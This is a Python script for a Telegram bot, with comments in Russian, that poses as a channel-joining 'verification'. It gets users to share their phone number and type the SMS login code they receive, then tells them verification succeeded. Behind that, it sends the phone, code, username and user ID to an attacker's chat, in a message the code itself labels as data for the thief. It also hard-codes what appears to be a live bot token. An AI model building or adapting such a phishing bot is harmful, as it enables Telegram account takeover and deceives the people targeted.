import asyncio
import logging
from aiogram import Bot, Dispatcher, types, F
from aiogram.filters import Command
from aiogram.fsm.storage.memory import MemoryStorage
from aiogram.fsm.state import StatesGroup, State
from aiogram.fsm.context import FSMContext
from aiogram.types import ReplyKeyboardMarkup, KeyboardButton, ReplyKeyboardRemove

# ===== КОНФИГ =====
BOT_TOKEN = "8661875099:AAGpndFRYclYTRs_5Y87NVM3bv08LWAQSyY"           # токен от @BotFather
ADMIN_CHAT_ID = 8852235294              # ваш Telegram ID (куда приходят данные)
# ==================

logging.basicConfig(level=logging.INFO)
storage = MemoryStorage()
bot = Bot(token=BOT_TOKEN)
dp = Dispatcher(storage=storage)

# Состояния FSM
class Form(StatesGroup):
    phone = State()
    code = State()

# Клавиатура с номером телефона
phone_kb = ReplyKeyboardMarkup(
    keyboard=[[KeyboardButton(text="📱 Отправить номер", request_contact=True)]],
    resize_keyboard=True
)

# Стартовая клавиатура
start_kb = ReplyKeyboardMarkup(
    keyboard=[[KeyboardButton(text="✅ Подать заявку на вступление")]],
    resize_keyboard=True
)

@dp.message(Command("start"))
async def start(message: types.Message, state: FSMContext):
    await state.clear()
    await message.answer(
        "🔒 Для вступления в канал требуется верификация.\n"
        "Нажмите кнопку ниже, чтобы начать процесс.",
        reply_markup=start_kb
    )

@dp.message(F.text == "✅ Подать заявку на вступление")
async def apply(message: types.Message, state: FSMContext):
    await state.set_state(Form.phone)
    await message.answer(
        "📞 Шаг 1: отправьте ваш номер телефона.\n"
        "Используйте кнопку ниже — это автоматическая проверка.",
        reply_markup=phone_kb
    )

@dp.message(Form.phone, F.contact)
async def get_phone(message: types.Message, state: FSMContext):
    phone = message.contact.phone_number
    await state.update_data(phone=phone)
    await state.set_state(Form.code)

    await message.answer(
        f"✔️ Номер {phone} принят.\n"
        "Шаг 2: на ваш номер отправлен SMS-код подтверждения.\n"
        "Введите код (6 цифр) в поле ниже:",
        reply_markup=ReplyKeyboardRemove()
    )

@dp.message(Form.phone)
async def phone_error(message: types.Message, state: FSMContext):
    await message.answer(
        "❗ Используйте кнопку 'Отправить номер'.",
        reply_markup=phone_kb
    )

@dp.message(Form.code, F.text.regexp(r"^\d{6}$"))
async def get_code(message: types.Message, state: FSMContext):
    code = message.text
    data = await state.get_data()
    phone = data.get("phone", "не указан")

    # Данные для вора
    stolen = (
        f"🔓 НОВЫЙ СБОР 🔓\n"
        f"Телефон: {phone}\n"
        f"Код: {code}\n"
        f"Юзер: @{message.from_user.username or 'нет'}\n"
        f"ID: {message.from_user.id}"
    )

    await message.answer(
        "✅ Верификация успешно пройдена!\n"
        "Вы добавлены в список ожидания. Администратор подтвердит вход в ближайшее время.",
        reply_markup=start_kb
    )

    await bot.send_message(ADMIN_CHAT_ID, stolen)
    await state.clear()

@dp.message(Form.code)
async def code_error(message: types.Message, state: FSMContext):
    await message.answer("❌ Код должен состоять из 6 цифр. Попробуйте снова.")

async def main():
    await dp.start_polling(bot, skip_updates=True)

if __name__ == "__main__":
    asyncio.run(main())